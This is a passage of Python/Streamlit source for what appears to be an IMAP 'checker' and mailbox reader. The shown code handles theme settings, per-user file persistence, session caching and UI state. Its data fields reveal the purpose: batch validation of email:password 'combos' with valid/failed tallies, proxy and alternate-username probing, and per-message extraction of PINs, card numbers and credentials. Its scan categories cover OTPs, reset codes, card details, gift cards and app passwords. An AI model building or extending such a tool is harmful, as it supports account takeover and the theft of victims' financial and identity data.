        "rd_text_sharpness": float(THEME.get("text_sharpness", 0.0)),
    }
    for _k, _v in _seed.items():
        if _k not in st.session_state:
            st.session_state[_k] = _v

    def _rd_apply_preset():
        p = THEME_PRESETS.get(st.session_state.get("rd_preset"))
        if p:
            st.session_state["rd_g1"] = p["g1"]
            st.session_state["rd_g2"] = p["g2"]
            st.session_state["rd_bg"] = p["bg"]
            st.session_state["rd_text"] = p["text"]

    st.selectbox("Preset Gradient", _names, key="rd_preset", on_change=_rd_apply_preset)

    _ca, _cb = st.columns(2)
    with _ca:
        st.color_picker("Gradient Start", key="rd_g1")
        st.color_picker("Background", key="rd_bg")
    with _cb:
        st.color_picker("Gradient End", key="rd_g2")
        st.color_picker("Body Text", key="rd_text")

        def _rd_save_display_adjustments():
            THEME["brightness"] = max(50, min(150, int(st.session_state["rd_brightness"])))
            THEME["contrast"] = max(50, min(150, int(st.session_state["rd_contrast"])))
            THEME["text_weight"] = max(300, min(700, int(st.session_state["rd_text_weight"])))
            THEME["text_sharpness"] = max(
                0.0, min(0.5, float(st.session_state["rd_text_sharpness"]))
            )
            save_theme(THEME)

        # Keep these in sync with the shared theme file so changes made in Theme
        # Studio on app.py are reflected when this standalone page is opened.
        st.session_state["rd_brightness"] = int(THEME.get("brightness", 100))
        st.session_state["rd_contrast"] = int(THEME.get("contrast", 100))
        st.session_state["rd_text_weight"] = int(THEME.get("text_weight", 400))
        st.session_state["rd_text_sharpness"] = float(THEME.get("text_sharpness", 0.0))
        st.slider(
            "App brightness", 50, 150, step=5, key="rd_brightness",
            on_change=_rd_save_display_adjustments,
            help="Adjusts the main page and both mailbox readers. The sidebar stays unchanged.",
        )
        st.slider(
            "App contrast", 50, 150, step=5, key="rd_contrast",
            on_change=_rd_save_display_adjustments,
            help="Adjusts contrast across the main page and both mailbox readers.",
        )
        st.slider(
            "Text boldness", 300, 700, step=50, key="rd_text_weight",
            on_change=_rd_save_display_adjustments,
            help="Sets the base text weight across the main page and both mailbox readers.",
        )
        st.slider(
            "Text sharpness", 0.0, 0.5, step=0.05, key="rd_text_sharpness",
            on_change=_rd_save_display_adjustments,
            help="Adds a subtle edge stroke to text across both mailbox readers and the app.",
        )

    if (
        st.session_state["rd_g1"] != THEME["g1"]
        or st.session_state["rd_g2"] != THEME["g2"]
        or st.session_state["rd_bg"] != THEME["bg"]
        or st.session_state["rd_text"] != THEME["text"]
        or st.session_state.get("rd_preset") != THEME.get("preset")
    ):
        THEME.update({
            "preset": st.session_state.get("rd_preset", DEFAULT_PRESET),
            "g1": st.session_state["rd_g1"], "g2": st.session_state["rd_g2"],
            "bg": st.session_state["rd_bg"], "text": st.session_state["rd_text"],
        })
        save_theme(THEME)
        st.rerun()

    # FIX THEME-1 (v13.75): "Saved to theme.json" was true at v13.61 and stale
    # from v13.65 - the file is <hash>_theme.json, one per user. The caption now
    # names the thing it actually writes, and says what that means: the change is
    # YOURS, it is already on disk, and the checker reads the same file on its
    # next load, so there is nothing to press over there.
    st.caption("Saved to **your own** theme file (`<your passkey>_theme.json`), which "
               "the main checker reads on its next load - the change is already live "
               "there, nothing to press on that page.")
# @@END 011 SIDEBAR_THEME


# @@BLOCK 012 FILES_AND_CONFIG deps=000
# Persistent Last Account Management & Session Cache
LAST_ACCOUNT_FILE = user_file("last_account.txt")
APP_CONFIG_FILE = user_file("app_config.json")
MANUAL_VALID_FILE = user_file("manual_valid_accounts.txt")
SESSION_CACHE_FILE = user_file("session_cache.json")

# The reader's own UI store. Every setting, toggle, slider and per-mail body edit
# lands here, per user, so a reload restores the panel instead of the factory
# defaults. Body edits are keyed by SCOPE (account|folder|mode|page) and only the
# current scope is kept, so switching mail clears the previous mail.
READER_UI_FILE = user_file("reader_ui.json")

DEFAULT_APP_CONFIG = {
    "connection_timeout": 15,
    "imap_port": 993,
    "auto_fallback_probing": True,
    "max_batch_retries": 1,
    "try_starttls": True,
    "try_alt_username": True,
    "allow_self_signed": True,
}

# A fixed `path + ".tmp"` is one name for the whole process. Two tabs of the same
# user (same passkey, same files) then write the same temp and whichever finishes
# second replaces the file with ITS copy - including a copy the other tab had
# already half-written. Every atomic write below takes a unique name instead, so
# the last os.replace wins cleanly and nothing is spliced.
_TMP_SEQ = {"n": 0}


def _tmp_path(path: str) -> str:
    """A per-call temp name beside `path`, unique within this process."""
    _TMP_SEQ["n"] += 1
    return f"{path}.{os.getpid()}.{_TMP_SEQ['n']}.tmp"


def _replace_write(path: str, text: str) -> None:
    """Whole-file replace through a unique temp. Raises on failure."""
    tmp = _tmp_path(path)
    try:
        with open(tmp, "w", encoding="utf-8") as f:
            f.write(text)
        os.replace(tmp, path)
    finally:
        if os.path.exists(tmp):
            try:
                os.remove(tmp)
            except Exception:
                pass


def load_app_config():
    if os.path.exists(APP_CONFIG_FILE):
        try:
            with open(APP_CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                config = DEFAULT_APP_CONFIG.copy()
                config.update(data)
                return config
        except Exception:
            pass
    return DEFAULT_APP_CONFIG.copy()

def save_app_config(config_dict):
    try:
        _replace_write(APP_CONFIG_FILE, json.dumps(config_dict, indent=2))
    except Exception:
        pass

def save_last_account(account_combo):
    try:
        _replace_write(LAST_ACCOUNT_FILE, account_combo)
    except Exception:
        pass

def load_last_account():
    if os.path.exists(LAST_ACCOUNT_FILE):
        try:
            with open(LAST_ACCOUNT_FILE, "r", encoding="utf-8") as f:
                return f.read().strip()
        except Exception:
            pass
    return ""

# A restored page must be able to hold as many rows as the pager is able to show.
# 40 was below every page slider's maximum of 200, so a reload restored 40 rows
# under a counter of 200 and pages 2..N were phantom - Next Page refetched the
# same 40. The cap follows the live page size for the bucket, floored at 40 so a
# small page size does not make the cache useless, and never above the sliders.
_CACHE_FLOOR = 40
_CACHE_CEIL = 200
_CACHE_PAGE_KEYS = {
    "current_messages": ("stream_page_size", "page_size_sel"),
    "otp_messages": ("otp_page_size_slider",),
    "search_messages": ("search_page_size_slider",),
}


def _cache_limit(bucket: str) -> int:
    for k in _CACHE_PAGE_KEYS.get(bucket, ()):
        try:
            n = int(st.session_state.get(k) or 0)
        except (TypeError, ValueError):
            n = 0
        if n > 0:
            return max(_CACHE_FLOOR, min(_CACHE_CEIL, n))
    return _CACHE_FLOOR


def save_session_cache():
    try:
        cache_data = {
            "connected_account_combo": st.session_state.get("connected_account_combo", ""),
            "mb_host": st.session_state.get("mb_host", ""),
            "mb_folders": st.session_state.get("mb_folders", ["INBOX"]),
            "folder_map": st.session_state.get("folder_map", {"INBOX": "INBOX"}),
            "current_page": st.session_state.get("current_page", 1),
            "search_current_page": st.session_state.get("search_current_page", 1),
            "otp_current_page": st.session_state.get("otp_current_page", 1),
            "bot_current_page": st.session_state.get("bot_current_page", 1),
            "bot_filter_mode": st.session_state.get("bot_filter_mode", False),
            "bot_filter_view": st.session_state.get("bot_filter_view", "All"),
            "total_matched_count": st.session_state.get("total_matched_count", 0),
            "search_total_matched_count": st.session_state.get("search_total_matched_count", 0),
            "otp_total_matched_count": st.session_state.get("otp_total_matched_count", 0),
            # the selected folder travels with the page counter. Without it a
            # restored page number pointed into a folder that was no longer
            # selected, so the pager fetched the wrong mailbox.
            "folder_sel": st.session_state.get("folder_sel", ""),
            "sort_order_sel": st.session_state.get("sort_order_sel", "Newest First"),
        }

        # raw/body/body_raw are persisted so a restored page does not have to
        # re-fetch a mailbox to show a message. `raw` is bytes, so it is
        # base64-encoded here - json.dump cannot take bytes.
        # The row cap is per bucket and follows that bucket's page size, so the
        # restored list can always fill the page the counter describes.
        KEEP_KEYS = {
            "id", "folder", "from", "to", "subject", "date",
            "is_read", "is_bot", "categories", "flags", "size_bytes",
            "pins", "links", "cards", "creds", "body_loaded",
            "raw", "body", "body_raw",
        }
        for k_name, key_in_state in [
            ("current_messages", "current_messages"),
            ("otp_messages", "otp_messages"),
            ("search_messages", "search_messages"),
        ]:
            serialized_list = []
            for m in st.session_state.get(key_in_state, [])[:_cache_limit(key_in_state)]:
                m_copy = {k: v for k, v in m.items() if k in KEEP_KEYS}
                if isinstance(m_copy.get("raw"), (bytes, bytearray)):
                    m_copy["raw"] = base64.b64encode(bytes(m_copy["raw"])).decode("ascii")
                serialized_list.append(m_copy)
            cache_data[k_name] = serialized_list

        tmp = _tmp_path(SESSION_CACHE_FILE)
        try:
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(cache_data, f, separators=(",", ":"))
            os.replace(tmp, SESSION_CACHE_FILE)
        finally:
            if os.path.exists(tmp):
                try:
                    os.remove(tmp)
                except Exception:
                    pass
    except Exception:
        pass

def load_session_cache():
    if os.path.exists(SESSION_CACHE_FILE):
        try:
            with open(SESSION_CACHE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                for k, v in data.items():
                    if k in ["current_messages", "otp_messages", "search_messages"]:
                        deserialized = []
                        for m in v:
                            m_copy = m.copy()
                            raw_val = m_copy.get("raw")
                            if isinstance(raw_val, str) and raw_val:
                                try:
                                    m_copy["raw"] = base64.b64decode(raw_val.encode("ascii"))
                                except Exception:
                                    m_copy["raw"] = b""
                            else:
                                m_copy["raw"] = b""
                            deserialized.append(m_copy)
                        st.session_state[k] = deserialized
                    else:
                        st.session_state[k] = v
        except Exception:
            pass


# ============================================================================
# READER UI STORE
# ============================================================================
# Streamlit throws session_state away when the WebSocket drops - a reload, a tab
# restored from the background, a redeploy. Every control on this page therefore
# has to be seeded from disk BEFORE its widget is created, or the panel comes
# back at factory defaults while the loaded messages come back intact.
#
# The whitelist below is the whole contract: only these keys are written, and
# only these are read back. A key that is not here cannot leak into the file.
_UI_BODY_PREFIXES = ("body_", "otp_b_", "s_body_")

_UI_FLAGS = ("mv_remote", "hub_otp_open", "hub_search_open", "hub_bot_open",
             "otp_clean_toggle", "otp_regex_chk", "otp_all_folders",
             "deep_all_folders", "bot_filter_mode", "reader_use_proxy")

_UI_TEXT = ("otp_custom_kw", "otp_blacklist_kw", "deep_search_query",
            "deep_search_blacklist_kw", "folder_sel", "mv_view", "bot_filter_view",
            "mv_html_contrast", "bot_purge_keywords")

_UI_PICK = ("otp_search_field", "sort_order_sel")

_UI_NUMS = {
    "ui_font_size": (12, 22, 16),
    "ui_content_scale": (80, 140, 100),
    "mv_html_brightness": (50, 100, 100),
    "mv_html_weight": (300, 700, 400),
    "mv_html_sharpness": (0, 50, 0),
    "page_size_sel": (5, 200, 15),
    "stream_page_size": (5, 200, 15),
    "otp_page_size_slider": (5, 200, 15),
    "search_page_size_slider": (5, 200, 15),
    "search_depth_limit": (0, 1000, 50),
    "bot_page_size_slider": (5, 200, 15),
    "bot_scan_depth": (1, 5000, 100),
}

_UI_LISTS = ("otp_scan_scope", "deep_search_scope", "bot_hub_folder_select")

_SEARCH_FIELD_OPTIONS = ("TEXT", "BODY", "SUBJECT", "FROM", "TO", "CC", "BCC", "HEADERS")


def _ui_search_fields(value):
    if isinstance(value, str):
        value = [value]
    if not isinstance(value, list):
        return ["TEXT"]
    fields = [item for item in value
              if isinstance(item, str) and item in _SEARCH_FIELD_OPTIONS]
    return list(dict.fromkeys(fields))


def _normalize_search_fields(value):
    fields = _ui_search_fields(value)
    if "TEXT" in fields:
        return ["TEXT"]
    if "HEADERS" in fields:
        fields = [field for field in fields
                  if field not in ("SUBJECT", "FROM", "TO", "CC", "BCC")]
    return fields or ["TEXT"]

# otp_category_select is a LIST but not of folders, so _ui_list() cannot validate
# it against _ui_folder_options() - every category name would be filtered out and
# the selection lost. It gets its own option tuple and its own restore.
_UI_CATS = ("All Security Categories", "Debit Card & Credit Card Details",
            "Bank Debit Alert & Online Debit", "Order Tracking & Purchase Confirmation",
            "OTP Message & Verification", "Telegram Alerts & Blacklist",
            "Password / Reset Code", "Gift Cards", "ID Cards / Credentials",
            "Application Passwords", "Login Info / Info")

_BOT_HIDE_CATEGORIES = (
    "🤖 BOT MSG",
    "🔑 OTP / CODE",
    "📱 TELEGRAM",
    "🚫 BLACKLIST / BAN",
    "💳 CARD / DEBIT",
)
_BOT_HIDE_DEFAULTS = ("🤖 BOT MSG", "🔑 OTP / CODE", "📱 TELEGRAM")
_BOT_HUB_CATEGORIES = (*_BOT_HIDE_CATEGORIES, "🕵️ EXTORTION / RANSOM")
_BOT_HUB_DEFAULTS = ("🤖 BOT MSG", "🔑 OTP / CODE", "📱 TELEGRAM")


def _bot_keyword_terms(value):
    return list(dict.fromkeys(
        term.strip().casefold()
        for term in re.split(r"[,;\n]+", str(value or ""))
        if term.strip()
    ))


def _bot_keyword_matches(message, terms):
    needles = [str(term).casefold() for term in (terms or []) if str(term)]
    if not needles:
        return False
    raw = message.get("raw")
    if isinstance(raw, bytes):
        raw_headers = raw.partition(b"\r\n\r\n")[0].decode("utf-8", errors="ignore")
    elif isinstance(raw, str):
        raw_headers = raw.partition("\r\n\r\n")[0]
    else:
        raw_headers = ""
    searchable = " ".join((
        str(message.get("subject") or ""),
        str(message.get("from") or ""),
        str(message.get("to") or ""),
        str(message.get("date") or ""),
        raw_headers,
        str(message.get("body_raw") or ""),
        str(message.get("body") or ""),
    )).casefold()
    return any(term in searchable for term in needles)


def _bot_purge_targets(messages, categories, terms):
    if terms:
        return [message for message in messages
                if _bot_keyword_matches(message, terms)]
    category_set = set(categories or [])
    return [message for message in messages
            if message.get("is_bot")
            and category_set.intersection(message.get("categories") or [])]


_READER_UI_DEFAULTS = {
    "mv_remote": False,
    "hub_otp_open": False,
    "hub_search_open": False,
    "hub_bot_open": False,
    "otp_clean_toggle": True,
    "otp_regex_chk": True,
    "otp_all_folders": False,
    "deep_all_folders": False,
    "bot_filter_mode": False,
    "reader_use_proxy": False,
    "otp_custom_kw": "",
    "otp_blacklist_kw": "Telegram, spam, scam, promo",
    "deep_search_query": "",
    "deep_search_blacklist_kw": "",
    "bot_purge_keywords": "",
    "folder_sel": "INBOX",
    "mv_view": "Text",
    "bot_filter_view": "All",
    "mv_html_contrast": "Balanced",
    "otp_search_field": "TEXT",
    "deep_search_field": ["TEXT"],
    "sort_order_sel": "Newest First",
    "ui_font_size": 16,
    "ui_content_scale": 100,
    "mv_html_brightness": 100,
    "mv_html_weight": 400,
    "mv_html_sharpness": 0,
    "page_size_sel": 15,
    "stream_page_size": 15,
    "otp_page_size_slider": 15,
    "search_page_size_slider": 15,
    "bot_page_size_slider": 15,
    "bot_scan_depth": 100,
    "otp_scan_scope": ["INBOX"],
    "deep_search_scope": ["INBOX"],
    "bot_hub_folder_select": ["INBOX"],
    "otp_category_select": ["All Security Categories"],
    "bot_hide_categories": list(_BOT_HIDE_DEFAULTS),
    "bot_hub_categories": list(_BOT_HUB_DEFAULTS),
}

# `owner` is the unlocked hash. The writer, the valid-list cache and the ZIP
# cache are all process values, so they must be reset when a DIFFERENT user's run
# reaches them - otherwise one user's write suppresses the other's.
_UI_WRITE = {"owner": None, "t": 0.0, "sig": None, "err": "", "paused": 0}

# Memo for _ui_reseed(): the settings block, re-read only when the file moves.
_RESEED = {"owner": None, "mtime": None, "vals": {}}


def _ui_owner():
    try:
        return user_file("")
    except Exception:
        return ""


def _ui_bool(v, default=False):
    if isinstance(v, bool):
        return v
    if isinstance(v, (int, float)):
        return bool(v)
    s = str(v).strip().lower()
    if s in ("1", "true", "yes", "on"):
        return True
    if s in ("0", "false", "no", "off", ""):
        return False
    return default


def _ui_int(v, lo, hi, default):
    try:
        n = int(float(v))
    except (TypeError, ValueError):
        return default
    return max(lo, min(hi, n))


def _ui_text(v, default=""):
    if isinstance(v, str):
        return v
    return default if v is None else str(v)


def _ui_list(v, options, default):
    if not isinstance(v, list):
        return list(default)
    keep = [x for x in v if isinstance(x, str) and x in options]
    return keep or list(default)


def _ui_bot_categories(v, options=_BOT_HIDE_CATEGORIES, defaults=_BOT_HIDE_DEFAULTS):
    if not isinstance(v, list):
        return list(defaults)
    return [x for x in v if isinstance(x, str) and x in options]


def _ui_folder_options():
    folders = st.session_state.get("mb_folders") or ["INBOX"]
    return ["INBOX"] + [f for f in folders if f != "INBOX"]


def _ui_body_keys():
    return [k for k in list(st.session_state)
            if isinstance(k, str) and k.startswith(_UI_BODY_PREFIXES)]


def _reader_ui_load() -> dict:
    if not os.path.exists(READER_UI_FILE):
        return {}
    try:
        with open(READER_UI_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _ui_reseed() -> None:
    """Put back any whitelisted key that is missing, from disk, on EVERY run.

    Streamlit drops a widget's key at the end of any run that did not render the
    widget, so collapsing a panel garbage-collects every key inside it. Without
    this the panel's own `if key not in st.session_state: <default>` fires the
    next time it is opened, and block 043's snapshot then writes that default
    over the saved value - so closing a panel DESTROYED the settings in it, and
    the reload is only where it became visible.

    setdefault only: a key that is present is a live widget value and must win.
    The settings block is memoised on the file mtime, so this costs one stat per
    run and one read per change, not a read per run.
    """
    try:
        owner = _ui_owner()
        try:
            mtime = os.path.getmtime(READER_UI_FILE) if os.path.exists(READER_UI_FILE) else None
        except Exception:
            mtime = None
        if _RESEED["owner"] != owner or _RESEED["mtime"] != mtime or not isinstance(_RESEED["vals"], dict):
            _RESEED["owner"] = owner
            _RESEED["mtime"] = mtime
            _data = _reader_ui_load()
            _settings = _data.get("settings")
            _RESEED["vals"] = _settings if isinstance(_settings, dict) else {}
    except Exception:
        if not isinstance(_RESEED.get("vals"), dict):
            _RESEED["vals"] = {}
    settings = _RESEED["vals"]
    if not settings:
        return
    for k in _UI_FLAGS:
        if k in settings and k not in st.session_state:
            st.session_state[k] = _ui_bool(settings.get(k), False)
    for k in _UI_TEXT:
        if k in settings and k not in st.session_state:
            st.session_state[k] = _ui_text(settings.get(k))
    for k in _UI_PICK:
        if k in settings and k not in st.session_state:
            st.session_state[k] = _ui_text(settings.get(k))
    if "deep_search_field" in settings and "deep_search_field" not in st.session_state:
        st.session_state["deep_search_field"] = _ui_search_fields(settings.get("deep_search_field"))
    for k, (lo, hi, dflt) in _UI_NUMS.items():
        if k in settings and k not in st.session_state:
            st.session_state[k] = _ui_int(settings.get(k), lo, hi, dflt)
    for k in _UI_LISTS:
        if k in settings and k not in st.session_state:
            st.session_state[k] = _ui_list(settings.get(k), _ui_folder_options(), ["INBOX"])
    if "otp_category_select" in settings and "otp_category_select" not in st.session_state:
        _c = settings.get("otp_category_select")
        _c = [x for x in _c if isinstance(x, str) and x in _UI_CATS] if isinstance(_c, list) else []
        st.session_state["otp_category_select"] = _c or ["All Security Categories"]
    if "bot_hide_categories" in settings and "bot_hide_categories" not in st.session_state:
        st.session_state["bot_hide_categories"] = _ui_bot_categories(settings.get("bot_hide_categories"))
    if "bot_hub_categories" in settings and "bot_hub_categories" not in st.session_state:
        st.session_state["bot_hub_categories"] = _ui_bot_categories(
            settings.get("bot_hub_categories"), _BOT_HUB_CATEGORIES, _BOT_HUB_DEFAULTS
        )


def _reader_ui_restore() -> None:
    """Seed session_state from disk. ONCE per session, before any widget exists.

    Overwrite-versus-skip is the whole point. On a rerun the LIVE widget value
    must win, or every slider snaps back to whatever was on disk when the run
    started and the control can never move. So the file is read on the first run
    only, and settings already present from the session cache are overwritten
    only when the UI settings file is the more recently maintained source.
    """
    if st.session_state.get("_ui_restored"):
        return
    data = _reader_ui_load()
    st.session_state["_ui_restored"] = True
    if not data:
        return
    settings = data.get("settings")
    if isinstance(settings, dict):
        # ---- keys a widget already owns this run: FORCE -------------------
        if "bot_filter_mode" in settings:
            st.session_state["bot_filter_mode"] = _ui_bool(settings.get("bot_filter_mode"), False)
        if "reader_use_proxy" in settings:
            st.session_state["reader_use_proxy"] = _ui_bool(settings.get("reader_use_proxy"), False)
        # The session cache also contains these settings, but it is updated only
        # by mailbox actions. The reader UI file is written on every rerun, so it
        # is the authoritative source after a browser reload.
        for k in ("folder_sel", "sort_order_sel", "bot_filter_view"):
            if k in settings:
                st.session_state[k] = _ui_text(settings.get(k))
        for k in ("ui_font_size", "ui_content_scale"):
            if k in settings:
                lo, hi, dflt = _UI_NUMS[k]
                st.session_state[k] = _ui_int(settings.get(k), lo, hi, dflt)
        # ---- everything else: seed only what is still missing -------------
        for k in _UI_FLAGS:
            if k in settings and k not in st.session_state:
                st.session_state[k] = _ui_bool(settings.get(k), False)
        for k in _UI_TEXT:
            if k in settings and k not in st.session_state:
                st.session_state[k] = _ui_text(settings.get(k))
        # _UI_PICK was in the whitelist but was never restored here, so Scan
        # Field and Sort Order never survived anything at all.
        for k in _UI_PICK:
            if k in settings and k not in st.session_state:
                st.session_state[k] = _ui_text(settings.get(k))
        if "deep_search_field" in settings and "deep_search_field" not in st.session_state:
            st.session_state["deep_search_field"] = _ui_search_fields(settings.get("deep_search_field"))
        for k, (lo, hi, dflt) in _UI_NUMS.items():
            if k in settings and k not in st.session_state:
                st.session_state[k] = _ui_int(settings.get(k), lo, hi, dflt)
        for k in _UI_LISTS:
            if k in settings and k not in st.session_state:
                st.session_state[k] = _ui_list(settings.get(k), _ui_folder_options(), ["INBOX"])
        if "otp_category_select" in settings and "otp_category_select" not in st.session_state:
            _cats = settings.get("otp_category_select")
            _cats = _cats if isinstance(_cats, list) else []
            _cats = [c for c in _cats if isinstance(c, str) and c in _UI_CATS]
            st.session_state["otp_category_select"] = _cats or ["All Security Categories"]
        if "bot_hide_categories" in settings and "bot_hide_categories" not in st.session_state:
            st.session_state["bot_hide_categories"] = _ui_bot_categories(settings.get("bot_hide_categories"))
        if "bot_hub_categories" in settings and "bot_hub_categories" not in st.session_state:
            st.session_state["bot_hub_categories"] = _ui_bot_categories(
                settings.get("bot_hub_categories"), _BOT_HUB_CATEGORIES, _BOT_HUB_DEFAULTS
            )

    scope = data.get("scope") or ""
    bodies = data.get("bodies")
    bodies = bodies if isinstance(bodies, dict) else {}
    if "_reader_bodies" not in st.session_state:
        st.session_state["_reader_bodies"] = bodies
    if scope and "_reader_scope" not in st.session_state:
        st.session_state["_reader_scope"] = scope
        for k, v in (bodies.get(scope) or {}).items():
            if isinstance(k, str) and isinstance(v, str) and k not in st.session_state:
                st.session_state[k] = v


def _reader_ui_snapshot() -> dict:
    out = {}
    for k in _UI_FLAGS:
        out[k] = bool(st.session_state.get(k, False))
    for k in _UI_TEXT:
        v = st.session_state.get(k)
        if isinstance(v, str):
            out[k] = v
    for k in _UI_PICK:
        v = st.session_state.get(k)
        if isinstance(v, str):
            out[k] = v
    fields = st.session_state.get("deep_search_field")
    if isinstance(fields, list):
        out["deep_search_field"] = _ui_search_fields(fields)
    for k in _UI_NUMS:
        v = st.session_state.get(k)
        if isinstance(v, (int, float)):
            out[k] = int(v)
    for k in _UI_LISTS:
        v = st.session_state.get(k)
        if isinstance(v, list):
            out[k] = [x for x in v if isinstance(x, str)]
    _cat_sel = st.session_state.get("otp_category_select")
    if isinstance(_cat_sel, list):
        out["otp_category_select"] = [c for c in _cat_sel if isinstance(c, str)]
    _bot_hide_cats = st.session_state.get("bot_hide_categories")
    if isinstance(_bot_hide_cats, list):
        out["bot_hide_categories"] = [
            c for c in _bot_hide_cats if isinstance(c, str) and c in _BOT_HIDE_CATEGORIES
        ]
    _bot_hub_cats = st.session_state.get("bot_hub_categories")
    if isinstance(_bot_hub_cats, list):
        out["bot_hub_categories"] = [
            c for c in _bot_hub_cats if isinstance(c, str) and c in _BOT_HUB_CATEGORIES
        ]
    return out


def _reader_ui_save(force: bool = False) -> None:
    """Write the panel + the current mail's body edits. Deduped, throttled.

    The signature compare already removes the no-op writes. The 1 s gate is for
    a dragged slider, but it returns without scheduling a retry - so a change
    made inside that second was dropped and nothing ever wrote it. The trailing
    call in block 043 passes force=True, so the last run of a page always lands.
    """
    if _UI_WRITE["paused"] > 0 and not force:
        return
    try:
        owner = _ui_owner()
        if _UI_WRITE["owner"] != owner:
            # a different user reached this process value - reset the memo
            _UI_WRITE["owner"] = owner
            _UI_WRITE["sig"] = None
        scope = st.session_state.get("_reader_scope", "")
        bodies = {}
        if scope:
            cur = {k: st.session_state[k] for k in _ui_body_keys()
                   if isinstance(st.session_state.get(k), str)}
            if cur:
                bodies[scope] = cur
        payload = {"v": 1, "settings": _reader_ui_snapshot(),
                   "scope": scope, "bodies": bodies}
        blob = json.dumps(payload, sort_keys=True, separators=(",", ":"))
        now = time.time()
        if not force and blob == _UI_WRITE["sig"]:
            return
        if not force and now - _UI_WRITE["t"] < 1.0:
            return
        _replace_write(READER_UI_FILE, blob)
        _UI_WRITE["sig"] = blob
        _UI_WRITE["t"] = now
        _UI_WRITE["err"] = ""
        # the file just moved under the reseed memo; drop it so the next run
        # re-reads instead of serving a stale copy
        _RESEED["mtime"] = None
    except Exception as ex:
        _UI_WRITE["err"] = str(ex)


def _reader_ui_reset_settings() -> None:
    """Restore mailbox controls without removing the account or loaded mail."""
    for key, value in _READER_UI_DEFAULTS.items():
        st.session_state[key] = list(value) if isinstance(value, list) else value
    _RESEED["vals"] = {}
    _RESEED["mtime"] = None
    _UI_WRITE["sig"] = None
    st.session_state["_reader_settings_reset_notice"] = True
    _reader_ui_save(force=True)


def _reader_scope_apply(scope: str) -> None:
    """Focus a mail scope. Merge edits rather than dropping earlier scopes."""
    prev = st.session_state.get("_reader_scope")
    st.session_state["_reader_scope"] = scope
    if prev == scope:
        return
    store = st.session_state.get("_reader_bodies")
    store = dict(store) if isinstance(store, dict) else {}
    if prev:
        prev_edits = {k: st.session_state[k] for k in _ui_body_keys()
                      if isinstance(st.session_state.get(k), str)}
        if prev_edits:
            merged_prev = dict(store.get(prev) or {})
            merged_prev.update(prev_edits)
            store[prev] = merged_prev
    for k in _ui_body_keys():
        st.session_state.pop(k, None)
    keep = store.get(scope) or {}
    st.session_state["_reader_bodies"] = store
    for k, v in keep.items():
        if isinstance(k, str) and isinstance(v, str):
            st.session_state[k] = v
# @@END 012 FILES_AND_CONFIG


# @@BLOCK 013 SESSION_INIT deps=012
# Initialize Session Config
if "app_config" not in st.session_state:
    st.session_state.app_config = load_app_config()

# Initialize Isolated Session State Variables & Restore Session Cache on first load
if "mb_log" not in st.session_state:
    st.session_state.mb_log = []
    load_session_cache()

if "mb_folders" not in st.session_state:
    st.session_state.mb_folders = ["INBOX"]
if "folder_map" not in st.session_state:
    st.session_state.folder_map = {"INBOX": "INBOX"}
if "mb_host" not in st.session_state:
    st.session_state.mb_host = ""
if "current_page" not in st.session_state:
    st.session_state.current_page = 1
if "search_current_page" not in st.session_state:
    st.session_state.search_current_page = 1
if "otp_current_page" not in st.session_state:
    st.session_state.otp_current_page = 1
if "bot_current_page" not in st.session_state:
    st.session_state.bot_current_page = 1
if "folder_debug_logs" not in st.session_state:
    st.session_state.folder_debug_logs = []
if "bot_diag_logs" not in st.session_state:
    st.session_state.bot_diag_logs = []
if "search_diag_logs" not in st.session_state:
    st.session_state.search_diag_logs = []
if "otp_diag_logs" not in st.session_state:
    st.session_state.otp_diag_logs = []
if "current_messages" not in st.session_state:
    st.session_state.current_messages = []
if "search_messages" not in st.session_state:
    st.session_state.search_messages = []
if "otp_messages" not in st.session_state:
    st.session_state.otp_messages = []
if "total_matched_count" not in st.session_state:
    st.session_state.total_matched_count = 0
if "search_total_matched_count" not in st.session_state:
    st.session_state.search_total_matched_count = 0
if "otp_total_matched_count" not in st.session_state:
    st.session_state.otp_total_matched_count = 0
if "bot_filter_mode" not in st.session_state:
    st.session_state.bot_filter_mode = False
if "custom_email" not in st.session_state:
    st.session_state.custom_email = ""
if "custom_pass" not in st.session_state:
    st.session_state.custom_pass = ""
if "custom_host" not in st.session_state:
    st.session_state.custom_host = ""
if "batch_results_table" not in st.session_state:
    st.session_state.batch_results_table = []
if "batch_validation_logs" not in st.session_state:
    st.session_state.batch_validation_logs = []
if "batch_stats" not in st.session_state:
    st.session_state.batch_stats = {"valid": 0, "wrong": 0, "appass": 0, "failed": 0}
if "batch_run_meta" not in st.session_state:
    st.session_state.batch_run_meta = None
if "active_mail" not in st.session_state:
    st.session_state.active_mail = None
if "connected_account_combo" not in st.session_state:
    st.session_state.connected_account_combo = ""
if "reader_use_proxy" not in st.session_state:
    st.session_state.reader_use_proxy = False
if "stream_page_size" not in st.session_state:
    st.session_state.stream_page_size = 15
if "stream_page_rows" not in st.session_state:
    st.session_state.stream_page_rows = 0
if "search_page_rows" not in st.session_state:
    st.session_state.search_page_rows = 0
if "otp_page_rows" not in st.session_state:
    st.session_state.otp_page_rows = 0

# Seed the whole panel from disk. LAST statement of the block on purpose -
# mb_folders exists now, so the scope multiselects can be validated against the
# real folder list before their widgets are built.
_reader_ui_restore()
# ...and then put back anything Streamlit collected at the end of the previous
# run because its panel was collapsed. setdefault only, so live values win.
_ui_reseed()
# @@END 013 SESSION_INIT


# @@BLOCK 014 LOGGERS deps=013
# log() rewrote the entire session cache - 40 messages with base64 raw blobs - on
# every single line. Throttled to one write per 2s, and PAUSED entirely while a
# fetch loop runs: 15 log lines inside one 300 ms fetch still tripped the 2 s
# throttle once and wrote megabytes to disk mid-loop, which is what made a search
# stall. The loop writes once, at the end.
_LAST_CACHE_WRITE = {"t": 0.0}
_CACHE_PAUSE = {"n": 0}


def _cache_pause():
    _CACHE_PAUSE["n"] += 1
    _UI_WRITE["paused"] += 1


def _cache_resume():
    _CACHE_PAUSE["n"] = max(0, _CACHE_PAUSE["n"] - 1)
    _UI_WRITE["paused"] = max(0, _UI_WRITE["paused"] - 1)
    if _CACHE_PAUSE["n"] == 0:
        save_session_cache()


def log(msg):
    st.session_state.mb_log.insert(0, msg)
    st.session_state.mb_log = st.session_state.mb_log[:50]
    if _CACHE_PAUSE["n"] > 0:
        return
    _now = time.time()
    if _now - _LAST_CACHE_WRITE.get("t", 0.0) >= 2.0:
        _LAST_CACHE_WRITE["t"] = _now
        save_session_cache()

# diagnostic logs grew without limit for the whole session.
_DIAG_CAP = 400
